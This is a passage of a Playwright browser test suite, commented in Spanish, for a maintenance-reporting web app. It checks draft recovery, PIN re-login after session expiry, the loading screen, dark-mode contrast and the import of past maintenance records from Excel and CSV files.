    await p.evaluate(() => showPanel('cronograma')); await p.click('#cronAtajoEntrega');
    await p.waitForTimeout(1200);
    const r3 = { otro: await p.inputValue('#et_novedadesTurno') };
    await preparar(p);
    await p.evaluate(() => showPanel('cronograma')); await p.click('#cronAtajoEntrega');
    await p.waitForTimeout(1200);
    r3.mismo = await p.inputValue('#et_novedadesTurno');
    r3.aviso = await p.evaluate(() => document.querySelector('#cronEntregaTurnoWrap .borrador-aviso')?.textContent.replace(/\s+/g, ' ').trim() || '');
    await p.click('.borrador-aviso button');
    await p.waitForTimeout(700); // la ventana no atiende toques en su primer medio segundo
    await p.click('.confirmar-ventana button:has-text("Descartar")');
    await p.waitForTimeout(1200);
    r3.trasDescartar = await p.inputValue('#et_novedadesTurno');
    r3.avisoTras = await p.evaluate(() => !!document.querySelector('#cronEntregaTurnoWrap .borrador-aviso'));
    r3.borradores = await claves();
    check('iPhone: después de recargar vuelve lo escrito, con aviso de recuperado; otra persona en el mismo celular no lo ve',
      r3.otro === '' && r3.mismo === texto && /Se recuperó lo que escribiste/.test(r3.aviso), r3);
    check('iPhone: "Descartar" deja el formulario vacío y borra el borrador', r3.trasDescartar === '' && !r3.avisoTras && !r3.borradores.some(k => /entregaTurno/.test(k)), r3);

    // 4. Vence la sesión al guardar: se vuelve a entrar con el PIN sin
    //    recargar; lo escrito sigue y al tocar Guardar queda guardado.
    let vencida = false, pinBueno = '246810'; const tokens = [];
    await p.route('**/sheets/v4/**', route => {
      tokens.push(route.request().headers().authorization || '');
      return vencida ? route.fulfill({ status: 401, contentType: 'application/json', body: '{"ok":false,"mensaje":"Sesión inválida o vencida."}' }) : route.fallback();
    });
    await p.route('**/login', route => {
      const d = JSON.parse(route.request().postData() || '{}');
      return d.pin === pinBueno
        ? route.fulfill({ status: 200, contentType: 'application/json', body: JSON.stringify({ ok: true, session: 'SESS.nuevo', nombre: 'Ana Prueba', rol: 'operario' }) })
        : route.fulfill({ status: 401, contentType: 'application/json', body: JSON.stringify({ ok: false, mensaje: 'Documento o PIN incorrecto.' }) });
    });
    const filasAntes = await filas();
    await p.evaluate(() => { window.__sinRecargar = 1; });
    await p.fill('#et_novedadesTurno', texto);
    vencida = true;
    await p.click(guardar);
    await p.waitForTimeout(1200);
    const r4 = { msg: await msg(), ventana: await p.evaluate(() => document.querySelector('#modalSesionExpirada')?.innerText.replace(/\s+/g, ' ').trim() || '') };
    r4.focoEnPin = await p.evaluate(() => document.activeElement?.id);
    await p.fill('#sesionExpiradaPin', '1111');
    await p.keyboard.press('Enter');
    await p.waitForTimeout(800);
    r4.errorPin = await p.evaluate(() => document.getElementById('sesionExpiradaError')?.textContent || '');
    await p.fill('#sesionExpiradaPin', pinBueno);
    vencida = false;
    await p.click('#sesionExpiradaBtn');
    await p.waitForTimeout(800);
    r4.cerrada = await p.evaluate(() => !document.getElementById('modalSesionExpirada'));
    r4.sinRecargar = await p.evaluate(() => window.__sinRecargar === 1);
    r4.token = await p.evaluate(() => [googleAccessToken, sessionStorage.getItem('gToken')].join(' '));
    r4.texto = await p.inputValue('#et_novedadesTurno');
    tokens.length = 0;
    await p.click(guardar);
    await p.waitForTimeout(2500);
    r4.msgDespues = await msg(); r4.filas = (await filas()) - filasAntes;
    r4.conPaseNuevo = tokens.length > 0 && tokens.every(t => t === 'Bearer SESS.nuevo');
    check('iPhone: con la sesión vencida al guardar, el mensaje dice que se vuelva a entrar con el PIN (no "cierra sesión") y la ventana pide el PIN',
      /la sesión venció/.test(r4.msg) && /sigue aquí/.test(r4.msg) && /12 horas/.test(r4.ventana) && r4.focoEnPin === 'sesionExpiradaPin', r4);
    check('iPhone: un PIN equivocado lo dice y la ventana sigue', /incorrecto/i.test(r4.errorPin), r4.errorPin);
    check('iPhone: con el PIN se sigue sin recargar, con el pase nuevo y lo escrito intacto; Guardar lo guarda una vez',
      r4.cerrada && r4.sinRecargar && r4.token === 'SESS.nuevo SESS.nuevo' && r4.texto === texto && /guardada correctamente/.test(r4.msgDespues) && r4.filas === 1 && r4.conPaseNuevo, r4);
    await p.unroute('**/sheets/v4/**'); await p.unroute('**/login');

    // 5. Se abre la app con el pase ya vencido: pide el PIN de una vez, con
    //    el documento escrito, en vez de dejar llenar un reporte que no se
    //    va a poder guardar.
    const r5 = await p.evaluate(() => {
      const b64 = o => btoa(JSON.stringify(o)).replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, '');
      sessionStorage.setItem('gUser', JSON.stringify({ name: 'Ana Prueba', email: '1234567', initials: 'AP' }));
      sessionStorage.setItem('gToken', 'h.' + b64({ doc: '1234567', exp: Math.floor(Date.now() / 1000) - 60 }) + '.f');
      return 0;
    });
    await p.reload({ waitUntil: 'load' }); await p.waitForTimeout(800);
    const r5b = await p.evaluate(() => ({ login: !!document.getElementById('loginOverlay'), doc: document.getElementById('loginDocumento')?.value,
      aviso: document.getElementById('loginError')?.textContent, token: googleAccessToken }));
    check('iPhone: al abrir con la sesión de 12 horas ya vencida, pide el PIN con el documento escrito', r5b.login && r5b.doc === '1234567' && /12 horas/.test(r5b.aviso) && !r5b.token, { r5, r5b });
    check('iPhone: reportes a medias sin errores de JS', errs.length === 0, errs.slice(0, 3));
    await ctx.close();
  }
  {
    // Borrador en todos los formularios de reportes de todas las sedes: lo
    // escrito sigue ahí después de mirar otra pestaña y volver.
    const ctx = await b.newContext({ viewport: { width: 1280, height: 900 }, timezoneId: 'America/Bogota' });
    await ctx.route('**/*.workers.dev/**', r => r.fulfill({ status: 404, contentType: 'application/json', body: '{"ok":false}' }));
    await ctx.route('**/sheets/v4/**', sheetsEnMemoria().route);
    const p = await ctx.newPage();
    const errs = []; p.on('pageerror', e => errs.push(String(e).slice(0, 200)));
    await p.goto(BASE, { waitUntil: 'load' }); await p.waitForTimeout(400);
    const sedes = await p.evaluate(() => Object.keys(OPERACIONES));
    const malos = [], probados = [];
    for (const sede of sedes) {
      await p.evaluate(s => {
        document.getElementById('loginOverlay')?.remove();
        googleAccessToken = 'SESS.x'; usuarioRol = 'admin'; currentUser = { name: 'Ana Prueba', email: 'ana@x', initials: 'AP' };
        operacionActual = s; operacionAutenticada = true; GOOGLE_CONFIG.spreadsheetId = OPERACIONES[s].spreadsheetId;
        _aplicarRolUI();
      }, sede);
      await p.evaluate(() => showPanel('cronograma'));
      await p.waitForTimeout(900);
      const subs = await p.evaluate(() => [...document.querySelectorAll('#panel-cronograma .inv-subtab[data-crontab]')]
        .filter(b => b.offsetParent).map(b => b.dataset.crontab));
      const objetivos = ['temporal', ...subs.filter(s => s !== 'temporal')];
      for (const sub of objetivos) {
        const sel = await p.evaluate(async s => {
          cronMostrarSubTab(s); await new Promise(x => setTimeout(x, 700));
          if (s === 'temporal') return document.querySelector('#cronEntregaTurnoWrap')?.offsetParent ? '#cronEntregaTurnoWrap .card-body' : '';
          if (['entregasala', 'compresores', 'secadores', 'drycoolers', 'decorado', 'emergencia', 'presiondrycooler', 'formacion'].includes(s) || _pestanaFormato(s)) return '#' + CSS.escape('cronSub-' + s) + ' .card-body';
          return '';
        }, sub);
        if (!sel) continue;
        const campoLibre = sel => {
          const el = [...document.querySelectorAll(sel + ' input, ' + sel + ' textarea')]
            .find(i => i.offsetParent && !i.disabled && !i.readOnly && i.id && (i.tagName === 'TEXTAREA' || /^(text|number|)$/.test(i.getAttribute('type') || '')));
          return el ? el.id : '';
        };
        let id = await p.evaluate(campoLibre, sel);
        if (!id || /tecnicoOtro/i.test(id)) {
          // Los campos de medición salen al elegir el equipo (o al poner la bomba en ON).
          await p.evaluate(async sel => {
            for (const s of document.querySelectorAll(sel + ' select')) {
              if (!s.offsetParent || s.value || !/equipo|compresor|secador|dry|maquina|bomba|VibEstado/i.test(s.id)) continue;
              const op = [...s.options].find(o => o.value);
              if (op) { s.value = op.value; s.dispatchEvent(new Event('change', { bubbles: true })); }
            }
            await new Promise(x => setTimeout(x, 400));
          }, sel);
          id = await p.evaluate(campoLibre, sel);
        }
        if (!id) { malos.push(sede + '/' + sub + ': sin campo para escribir'); continue; }
        const valor = await p.evaluate(id => document.getElementById(id).inputMode === 'decimal' || document.getElementById(id).type === 'number' ? '7' : 'Prueba borrador', id);
        await p.fill('[id="' + id + '"]', valor);
        await p.evaluate(async s => { cronMostrarSubTab('dashboard'); await new Promise(x => setTimeout(x, 300)); cronMostrarSubTab(s); await new Promise(x => setTimeout(x, 900)); }, sub);
        const despues = await p.evaluate(id => document.getElementById(id)?.value, id);
        probados.push(sede + '/' + sub);
        if (despues !== valor) malos.push(`${sede}/${sub}: ${id} quedó "${despues}"`);
      }
      await p.evaluate(() => _borrarTodosLosBorradores());
    }
    // Las filas de equipos de la entrega de la sala no tienen id: se
    // reconocen por su columna (data-col).
    await p.evaluate(() => { operacionActual = 'zipaquira2'; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.zipaquira2.spreadsheetId; showPanel('cronograma'); });
    await p.waitForTimeout(900);
    await p.evaluate(async () => { cronMostrarSubTab('entregasala'); await new Promise(x => setTimeout(x, 900)); });
    const sala = await p.evaluate(() => {
      const c = document.querySelector('#cronSub-entregasala .card-body');
      const sel = [...c.querySelectorAll('select[data-col]')].find(x => x.offsetParent && [...x.options].some(o => o.value));
      const inp = [...c.querySelectorAll('input[data-col]')].find(x => x.offsetParent);
      return { sel: sel && sel.dataset.col, op: sel && [...sel.options].find(o => o.value).value, inp: inp && inp.dataset.col };
    });
    if (sala.sel && sala.inp) {
      await p.selectOption(`#cronSub-entregasala [data-col="${sala.sel}"]`, sala.op);
      await p.fill(`#cronSub-entregasala input[data-col="${sala.inp}"]`, '28');
      await p.evaluate(async () => { cronMostrarSubTab('dashboard'); await new Promise(x => setTimeout(x, 300)); cronMostrarSubTab('entregasala'); await new Promise(x => setTimeout(x, 1200)); });
      sala.despues = await p.evaluate(s => [document.querySelector(`#cronSub-entregasala [data-col="${s.sel}"]`)?.value, document.querySelector(`#cronSub-entregasala input[data-col="${s.inp}"]`)?.value], sala);
    }
    check('Borrador: la entrega de la sala conserva el estado y las lecturas de sus equipos (campos sin id)',
      !!sala.despues && sala.despues[0] === sala.op && sala.despues[1] === '28', sala);
    console.log('PROBADOS ' + probados.join(' '));
    check('Borrador: en todos los formularios de reportes de todas las sedes, lo escrito sigue después de mirar otra pestaña y volver',
      malos.length === 0 && probados.length >= 8, { malos, probados: probados.length });
    check('Borrador en todas las sedes: sin errores de JS', errs.length === 0, errs.slice(0, 3));
    await ctx.close();
  }
  {
    // Pantalla de carga (idea C): halo que respira, saludo como el de Inicio
    // y, al entrar, el logo vuela a su lugar en el encabezado.
    const { devices } = require('playwright');
    const abrir = async (opc, conSesion) => {
      const ctx = await b.newContext({ ...devices['iPhone 13'], ...opc });
      await ctx.route('**/*.workers.dev/**', r => r.fulfill({ status: 404, contentType: 'application/json', body: '{"ok":false}' }));
      await ctx.route('**/sheets/v4/**', sheetsEnMemoria().route);
      await ctx.addInitScript(s => {
        if (s) { sessionStorage.setItem('gUser', JSON.stringify({ name: 'ANA PÉREZ', email: '1234567', initials: 'AP' })); sessionStorage.setItem('gToken', 'SESS.x'); sessionStorage.setItem('gRol', 'operario'); }
        const o = Element.prototype.animate;
        Element.prototype.animate = function (...a) { if (this.classList && this.classList.contains('carga-logo')) { window.__vuelo = a[0][1].transform; window.__completaMs = Math.round(performance.now() - window.__completaDesde); } return o.apply(this, a); };
        const mirar = () => { const g = document.querySelector('.carga-saludo'); if (g && getComputedStyle(g).opacity === '1') window.__completaDesde = performance.now(); else requestAnimationFrame(mirar); };
        requestAnimationFrame(mirar);
      }, conSesion);
      const p = await ctx.newPage();
      const errs = []; p.on('pageerror', e => errs.push(String(e))); p.on('console', m => { if (m.type() === 'error' && /Content Security|Refused/.test(m.text())) errs.push(m.text().slice(0, 160)); });
      await p.goto(BASE, { waitUntil: 'commit' });
      await p.waitForSelector('#cargaSaludo', { state: 'attached' });
      const saludo = await p.evaluate(() => document.getElementById('cargaSaludo').textContent);
      await p.waitForFunction(() => !document.getElementById('pantallaCarga'), null, { timeout: 12000 }).catch(() => {});
      const fin = await p.evaluate(() => ({ completaMs: window.__completaMs || 0, queda: (() => { const c = document.getElementById('pantallaCarga'); return c ? (c.classList.contains('oculta') ? 'oculta' : 'visible') : 'quitada'; })(),
        vuelo: window.__vuelo || '', logoEncabezado: getComputedStyle(document.querySelector('.app-header .header-logo-img')).visibility, ingreso: !!document.getElementById('loginOverlay') }));
      await ctx.close();
      return { saludo, ...fin, errs };
    };
    const con = await abrir({}, true);
    const sin = await abrir({}, false);
    const quieto = await abrir({ reducedMotion: 'reduce' }, true);
    check('Pantalla de carga: con la sesión abierta saluda con el primer nombre, el logo vuela al encabezado y la pantalla se quita',
      /^Buen(os|as) (días|tardes|noches), Ana$/.test(con.saludo) && /^translate\(.+\) scale\(0?\.\d+\)$/.test(con.vuelo) && con.queda === 'quitada' && con.logoEncabezado === 'visible' && !con.ingreso, con);
    check('Pantalla de carga: el logo y el saludo se quedan completos un segundo antes de salir', con.completaMs >= 950 && con.completaMs < 3000, con);
    check('Pantalla de carga: sin sesión saluda sin nombre y solo se desvanece detrás del ingreso (sin vuelo)',
      /^Buen(os|as) (días|tardes|noches)$/.test(sin.saludo) && !sin.vuelo && sin.queda === 'quitada' && sin.ingreso, sin);
    check('Pantalla de carga: con "reducir movimiento" no hay vuelo, solo se desvanece', !quieto.vuelo && quieto.queda === 'quitada' && quieto.logoEncabezado === 'visible', quieto);
    check('Pantalla de carga: sin errores de JS ni bloqueos de la CSP', [con, sin, quieto].every(x => !x.errs.length), [con.errs, sin.errs, quieto.errs]);
  }
  {
    // Modo oscuro sin parches claros ni letra que no se lea: listas de
    // órdenes, el detalle con una observación interna, el Histórico y el
    // inventario de equipos, la herramienta incompleta, Movimientos del
    // inventario y Proyectos con su contrato cargado.
    const ctx = await b.newContext({ viewport: { width: 1366, height: 900 }, timezoneId: 'America/Bogota' });
    await ctx.route('**/*.workers.dev/**', r => r.fulfill({ status: 404, contentType: 'application/json', body: '{"ok":false}' }));
    const fake = sheetsEnMemoria();
    await ctx.route('**/sheets/v4/**', fake.route);
    await ctx.addInitScript(() => { try { localStorage.setItem('tema', 'dark'); } catch (_) {} });
    const p = await ctx.newPage();
    const errs = []; p.on('pageerror', e => errs.push(String(e)));
    await p.goto(BASE, { waitUntil: 'load' });
    await p.waitForTimeout(500);
    const proy = await p.evaluate(() => ({ id: PROY_SPREADSHEET_ID, cols: PROY_COLS }));
    const enHoja = (hoja, ...filas) => fake.crear(proy.id, hoja, [proy.cols[hoja], ...filas.map(f => proy.cols[hoja].map(c => f[c] ?? ''))]);
    enHoja('Proyectos', { Codigo: 'PRY-001', Nombre: 'Obra de prueba', FechaInicio: '2030-01-01', Estado: 'En ejecución', Moneda: 'COP' });
    enHoja('ProyectosAlcances', { Codigo: 'ALC-001', Proyecto: 'PRY-001', Alcance: 'Civil', ValorContrato: 1000, HorasProgramadas: 10, Orden: 1 }, { Codigo: 'ALC-002', Proyecto: 'PRY-001', Alcance: 'Eléctrico', ValorContrato: 500, HorasProgramadas: 0, Orden: 2 });
    enHoja('ProyectosPagos', { Codigo: 'PAG-0001', Proyecto: 'PRY-001', Fecha: '2030-01-15', Alcance: 'Civil', Monto: 300, PctAlcance: 30, Estado: 'Programado' }, { Codigo: 'PAG-0002', Proyecto: 'PRY-001', Fecha: '2030-02-15', Alcance: 'Civil', Monto: 700, PctAlcance: 70, Estado: 'Programado' }, { Codigo: 'PAG-0003', Proyecto: 'PRY-001', Fecha: '2030-02-20', Alcance: 'Eléctrico', Monto: 500, PctAlcance: 100, Estado: 'Programado' });
    const r = await p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      document.getElementById('loginOverlay')?.remove();
      googleAccessToken = 'SESS.x'; usuarioRol = 'admin'; operacionAutenticada = true; operacionActual = 'zipaquira';
      currentUser = { name: 'Ana Prueba', initials: 'AP', email: 'a@x' }; _aplicarRolUI();
      // Luminancia (WCAG) de un color tal como lo da getComputedStyle.
      const color = c => {
        const m = String(c).match(/rgba?\(([^)]+)\)/); if (!m) return null;
        const [rr, g, bb, a = 1] = m[1].split(/[\s,/]+/).filter(Boolean).map(Number);
        const f = v => { v /= 255; return v <= 0.03928 ? v / 12.92 : ((v + 0.055) / 1.055) ** 2.4; };
        return { L: 0.2126 * f(rr) + 0.7152 * f(g) + 0.0722 * f(bb), a };
      };
      const contraste = (x, y) => (Math.max(x, y) + 0.05) / (Math.min(x, y) + 0.05);
      // Lo que se ve detrás: el primer fondo opaco hacia arriba (null con un
      // degradado, que así no se puede medir).
      const fondoDe = el => {
        for (let x = el; x; x = x.parentElement) {
          const cs = getComputedStyle(x);
          if (/gradient/.test(cs.backgroundImage)) return null;
          const f = color(cs.backgroundColor); if (f && f.a >= 0.5) return f.L;
        }
        return color(getComputedStyle(document.body).backgroundColor).L;
      };
      const hallazgos = [];
      const revisar = (nombre, raiz) => {
        raiz.querySelectorAll('*').forEach(el => {
          if (el.closest('svg, canvas, .bandera')) return;
          const caja = el.getBoundingClientRect(); if (caja.width < 4 || caja.height < 4) return;
          const cs = getComputedStyle(el);
          if (cs.visibility === 'hidden' || Number(cs.opacity) < 0.3) return;
          const quien = el.id ? '#' + el.id : el.tagName.toLowerCase() + (typeof el.className === 'string' && el.className.trim() ? '.' + el.className.trim().split(/\s+/)[0] : '');
          const f = color(cs.backgroundColor);
          if (f && f.a >= 0.5 && f.L > 0.5) { hallazgos.push(`${nombre}: fondo claro en ${quien} (${cs.backgroundColor})`); return; }
          if (![...el.childNodes].some(n => n.nodeType === 3 && n.textContent.trim())) return;
          const t = color(cs.color), fondo = fondoDe(el);
          if (t && fondo !== null && contraste(t.L, fondo) < 3)
            hallazgos.push(`${nombre}: letra poco legible en ${quien} "${el.textContent.trim().slice(0, 30)}" (${cs.color})`);
        });
      };
      const hoy = _isoLocal(new Date());
      allOrdenes = [
        { id: 'P1', NumeroOrden: 'OT-P1', Title: 'Fuga en la línea', Equipo: 'CA1', Estado: 'Pendiente', Prioridad: 'Urgente', TipoMantenimiento: 'Correctivo',
          FechaInicio: hoy, Responsable: 'Técnico Uno', tareas: [{ descripcion: 'Revisar acople', ok: false, observacionFantasma: 'No había repuesto' }] },
        { id: 'R1', NumeroOrden: 'OT-R1', Title: 'Cambio de filtro', Equipo: 'CA2', Estado: 'Realizada', TipoMantenimiento: 'Preventivo', FechaInicio: hoy, FechaCierre: hoy },
        { id: 'C1', NumeroOrden: 'OT-C1', Title: 'Ajuste', Equipo: 'CA1', Estado: 'Cerrada', TipoMantenimiento: 'Correctivo', FechaInicio: hoy, FechaCierre: hoy },
      ];
      _ultimaCargaOrdenesMs = Date.now(); // recién cargadas: se pintan sin volver a leer
      for (const panel of ['pendientes', 'realizadas', 'lista']) {
        showPanel(panel); await espera(200); revisar(panel, document.getElementById('panel-' + panel));
      }
      await verDetalle('P1'); await espera(200); revisar('detalle', document.getElementById('panel-detalle'));
      showPanel('historico'); await espera(300); revisar('histórico', document.getElementById('panel-historico'));
      document.getElementById('histSelectorVista').value = 'inventario'; histCambiarVista(); await espera(300);
      _ieRenderTabla([{ Equipo: 'Extintor', Tipo: 'seguridad', Codificacion: 'EXT-1' }, { Equipo: 'Compresor', Tipo: 'operacion', Codificacion: 'CA1' }]);
      revisar('inventario de equipos', document.getElementById('panel-historico'));
      showPanel('cronograma'); await espera(300); cronMostrarSubTab('herramienta'); await espera(500);
      _invhPintarEstado(INVENTARIO_HERRAMIENTA[0].items[0].n, 'incompleta');
      revisar('herramienta', document.getElementById('panel-cronograma'));
      await abrirInventario('zipaquira'); await espera(300); invMostrarSubTab('movimiento'); await espera(300);
      revisar('movimientos', document.getElementById('panel-inventario'));
      await abrirProyectos(); await espera(500);
      for (const sub of ['caja', 'avance', 'alcances']) {
        proyMostrarSubTab(sub); await espera(300); revisar('proyectos/' + sub, document.getElementById('panel-proyectos'));
      }
      return { hallazgos, alcances: proyAlcances().length };
    });
    check('Modo oscuro: sin fondos claros ni letra poco legible (órdenes, detalle, Histórico, inventario, herramienta y Proyectos)',
      r.hallazgos.length === 0 && r.alcances > 0, { alcances: r.alcances, hallazgos: r.hallazgos.slice(0, 12), total: r.hallazgos.length });
    check('Modo oscuro: sin errores de JS', errs.length === 0, errs.slice(0, 2));
    await ctx.close();
  }
  {
    // Empalme: los mantenimientos anteriores se suben en un Excel (o CSV)
    // desde "Historial y documentos" de la ficha y quedan todos de una vez.
    const fake = sheetsEnMemoria();
    const { ctx, p, errs } = await nuevaPagina(b, { '**/sheets/v4/**': fake.route });
    const id = await p.evaluate(() => OPERACIONES.zipaquira2.spreadsheetId);
    await p.evaluate(async () => {
      document.getElementById('loginOverlay')?.remove();
      googleAccessToken = 'SESS.x'; usuarioRol = 'admin'; currentUser = { name: 'Ana Prueba', email: 'ana@x', initials: 'AP' };
      operacionActual = 'zipaquira2'; operacionAutenticada = true; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.zipaquira2.spreadsheetId;
      _aplicarRolUI();
      await showPanel('empalme');
      for (let i = 0; i < 80 && !document.querySelector('#empListaEquipos .emp-equipo'); i++) await new Promise(x => setTimeout(x, 100));
      empSeleccionarEquipo('JOY 2');
    });
    const excel = xlsxDePrueba([
      ['Historial de mantenimientos — compresores'], null,
      ['Equipo', 'Fecha de mantenimiento', 'Tipo de mantenimiento', 'Descripción del trabajo', 'Horómetro (h)', 'Realizado por', 'Fecha próximo mantenimiento'],
      ['JOY 2', { n: 45366 }, 'Preventivo', 'Cambio de filtros de aire y aceite', 42500, 'Contratista anterior', { n: 45550 }],
      ['', '02/09/2024', 'Correctivo', 'Cambio de sello del enfriador', '44.010', 'Contratista anterior'], // equipo en celda combinada
      ['Compresor JOY 21', { n: 45000, estilo: 2 }, 'Preventivo', 'Análisis de aceite', 61000, 'Laboratorio'],
      ['JOY 20', { n: 45400 }, 'Preventivo', 'Revisión general', 1000, 'X'], // no existe (y no es JOY 2)
      ['JOY 3', '', 'Preventivo', 'Sin fecha'],
      ['JOY 3', '31/02/2024', 'Preventivo', 'Fecha imposible'],
      ['JOY 2', { n: 45366, estilo: 2 }, 'Preventivo', 'Cambio de filtros de aire y aceite', 42500, 'Contratista anterior'], // repetida
      ['Total'],
    ]);
    const entrada = '#empFicha input[type="file"][data-onchange^="empLeerExcelMantenimientos"]';
    const subir = async (name, buffer) => {
      await p.setInputFiles(entrada, { name, mimeType: 'application/octet-stream', buffer });
      await p.waitForFunction(() => !/Leyendo/.test(document.getElementById('empf_mantImport').innerText), null, { timeout: 10000 });
      return p.evaluate(() => document.getElementById('empf_mantImport').innerText.replace(/\s+/g, ' ').trim());
    };
    const out = {};
    out.vista = await subir('historial.xlsx', excel);
    const antes = fake.peticiones.length;
    out.registro = await p.evaluate(async () => {
      await empRegistrarMantenimientosImportados();
      return {
        msg: document.getElementById('empf_mantImport').innerText.replace(/\s+/g, ' ').trim(),
        lista: [...document.querySelectorAll('#empf_mantLista tbody tr')].map(tr => tr.cells[0].textContent + ' ' + tr.cells[1].textContent).join(', '),
        cuenta: document.getElementById('empf_mantCuenta').textContent,
        ultimo: document.getElementById('empf_mantFecha').value + ' | ' + document.getElementById('empf_mantDetalle').value,
      };
    });
    out.anexos = fake.peticiones.slice(antes).filter(x => /EmpalmeMantenimientos/.test(x.ruta) && /:append/.test(x.ruta)).length;
    // Copias: la hoja en memoria sigue cambiando con las cargas siguientes.
    const hoja = fake.hoja(id, 'EmpalmeMantenimientos').map(f => [...f]);
    const ficha = fake.hoja(id, 'EmpalmeRecepcion').map(f => [...f]);
    const col = (filas, nombre) => filas[0].indexOf(nombre);
    out.otraVez = await subir('historial.xlsx', excel);
    // CSV guardado por Excel en Windows (sin UTF-8), sin columna de equipo: va al equipo abierto.
    out.csv = await subir('joy2.csv', Buffer.from('Fecha;Actividad;Observaciones\r\n15/01/2023;Limpieza del radiador;tensión revisada\r\n20-feb-2023;Cambio de correa;\r\n', 'latin1'));
    out.deshacer = await p.evaluate(async () => {
      await empRegistrarMantenimientosImportados();
      const obs = _emp.mantenimientos.find(m => m.Descripcion === 'Limpieza del radiador')?.Observaciones;
      const carga = _emp.mantenimientos.find(m => m.Descripcion === 'Cambio de correa')?.Carga;
      const conCsv = _empMantenimientosDe('JOY 2').length;
      window.confirmarAccion = async () => true;
      await empDeshacerCargaMantenimientos(carga);
      return { obs, conCsv, sinCsv: _empMantenimientosDe('JOY 2').length };
    });
    out.filasTrasDeshacer = fake.hoja(id, 'EmpalmeMantenimientos').length;
    out.xls = await subir('viejo.xls', Buffer.from([0xD0, 0xCF, 0x11, 0xE0, 0, 0, 0, 0]));
    out.final = await p.evaluate(() => {
      const acta = _htmlActaEmpalme('zipaquira2', []);
      usuarioRol = 'operario'; _aplicarRolUI(); empRenderFicha();
      const operario = {
        subir: getComputedStyle(document.querySelector('#empFicha .emp-mant-acciones')).display,
        quitar: document.querySelectorAll('#empf_mantLista .emp-mant-quitar').length,
        lista: document.querySelectorAll('#empf_mantLista tbody tr').length,
      };
      usuarioRol = 'admin'; _aplicarRolUI();
      return { acta: /Mantenimientos anteriores registrados<\/th><td>2, del 15\/03\/2024 al 02\/09\/2024/.test(acta) && /<b>3<\/b>mantenimientos anteriores registrados/.test(acta), operario };
    });
    // Como los archivos del empalme: EQUIPOS, FECHA, AÑO, ACTIVIDADES
    // REALIZADAS, HORÓMETRO y OBSERVACIONES. El año sale de AÑO: la FECHA
    // "1-oct" la guardó Excel con el año en que se escribió (2025) y es de
    // 2023; "10/08" y "15 de marzo" no lo traen. Horómetro y observaciones
    // pueden ir vacíos.
    out.sencillo = await subir('mantenimientos.xlsx', xlsxDePrueba([
      ['EQUIPOS', 'FECHA', 'AÑO', 'ACTIVIDADES REALIZADAS', 'HORÓMETRO', 'OBSERVACIONES'],
      ['CB1', { n: 45931, estilo: 3 }, 2023, 'Cambio de rodamientos del motor', 15200, 'Ruido en el rodamiento lado acople'],
      ['CB1', '10/08', 2024, 'Limpieza de radiador', '16.050', ''],
      ['JOY 3', '05/05/2024', 2024, 'Cambio de aceite', '', ''],
      ['JOY 3', '15 de marzo', '2023', 'Revisión de válvulas', '', 'Sin novedad'],
    ]));
    out.sencilloTablas = await p.evaluate(async () => {
      const vista = [...document.querySelectorAll('#empf_mantImport thead th')].map(th => th.textContent).join(',');
      await empRegistrarMantenimientosImportados();
      empSeleccionarEquipo('CB1');
      return { vista, lista: [...document.querySelectorAll('#empf_mantLista thead th')].map(th => th.textContent).join(','),
        filas: document.querySelectorAll('#empf_mantLista tbody tr').length, ultimo: document.getElementById('empf_mantDetalle').value };
    });
    check('Empalme: el Excel de mantenimientos se lee (título arriba, fechas de Excel y escritas, equipo en celdas combinadas) y dice qué se registra y qué no',
      /3 mantenimientos listos para registrar: JOY 2 \(2\), JOY 21 \(1\)/.test(out.vista) && /1 fila está repetida en el archivo/.test(out.vista)
      && /Fila 7: el equipo "JOY 20" no está en la lista de la sede/.test(out.vista) && /Fila 8: no tiene fecha/.test(out.vista)
      && /Fila 9: la fecha "31\/02\/2024" no se reconoce/.test(out.vista)
      && /Columnas: Equipo \(A\), Fecha de mantenimiento \(B\), Tipo de mantenimiento \(C\), Descripción del trabajo \(D\), Horómetro \(h\) \(E\), Realizado por \(F\)/.test(out.vista),
      out.vista);
    check('Empalme: se registran todos de una vez (una sola escritura) y el último mantenimiento queda en la ficha',
      out.anexos === 1 && hoja.length === 4 && /3 mantenimientos registrados en 2 equipos/.test(out.registro.msg)
      && hoja.slice(1).map(f => [f[col(hoja, 'Equipo')], f[col(hoja, 'Fecha')], f[col(hoja, 'Horometro')]].join(' ')).join(', ') === 'JOY 2 2024-03-15 42500, JOY 2 2024-09-02 44010, JOY 21 2023-03-15 61000'
      && out.registro.lista === '02/09/2024 Correctivo, 15/03/2024 Preventivo' && out.registro.cuenta === '(2)'
      && out.registro.ultimo === '2024-09-02 | Correctivo — Contratista anterior'
      && (ficha.find(f => f[0] === 'JOY 21') || [])[col(ficha, 'UltimoMantFecha')] === '2023-03-15',
      { anexos: out.anexos, hoja, registro: out.registro });
    check('Empalme: el mismo archivo otra vez no repite nada',
      /0 mantenimientos listos para registrar/.test(out.otraVez) && /4 ya estaban registrados/.test(out.otraVez) && !/Registrar \d/.test(out.otraVez), out.otraVez);
    check('Empalme: un CSV sin columna de equipo (codificación de Windows) va al equipo abierto, y "Deshacer esta carga" lo quita',
      /sin columna de equipo: todo va a JOY 2/.test(out.csv) && /2 mantenimientos listos para registrar: JOY 2 \(2\)/.test(out.csv)
      && out.deshacer.obs === 'tensión revisada' && out.deshacer.conCsv === 4 && out.deshacer.sinCsv === 2 && out.filasTrasDeshacer === 4,
      { csv: out.csv, deshacer: out.deshacer, filas: out.filasTrasDeshacer });
    check('Empalme: un .xls viejo pide guardarlo como .xlsx; el acta cuenta los mantenimientos; el operario los ve pero no sube ni borra',
      /Excel 97-2003 \(\.xls\).*\.xlsx/.test(out.xls) && out.final.acta
      && out.final.operario.subir === 'none' && out.final.operario.quitar === 0 && out.final.operario.lista === 2,
      { xls: out.xls, final: out.final });
    const filasSencillo = fake.hoja(id, 'EmpalmeMantenimientos').filter(f => f[col(hoja, 'Archivo')] === 'mantenimientos.xlsx')
      .map(f => ['Equipo', 'Fecha', 'Horometro', 'Observaciones'].map(c => f[col(hoja, c)]).join(' | ')).join(' / ');
    check('Empalme: el archivo con EQUIPOS, FECHA, AÑO, ACTIVIDADES REALIZADAS, HORÓMETRO y OBSERVACIONES se registra con el año de la columna AÑO',
      /Columnas: EQUIPOS \(A\), FECHA \(B\), AÑO \(C\), ACTIVIDADES REALIZADAS \(D\), HORÓMETRO \(E\), OBSERVACIONES \(F\)/.test(out.sencillo)
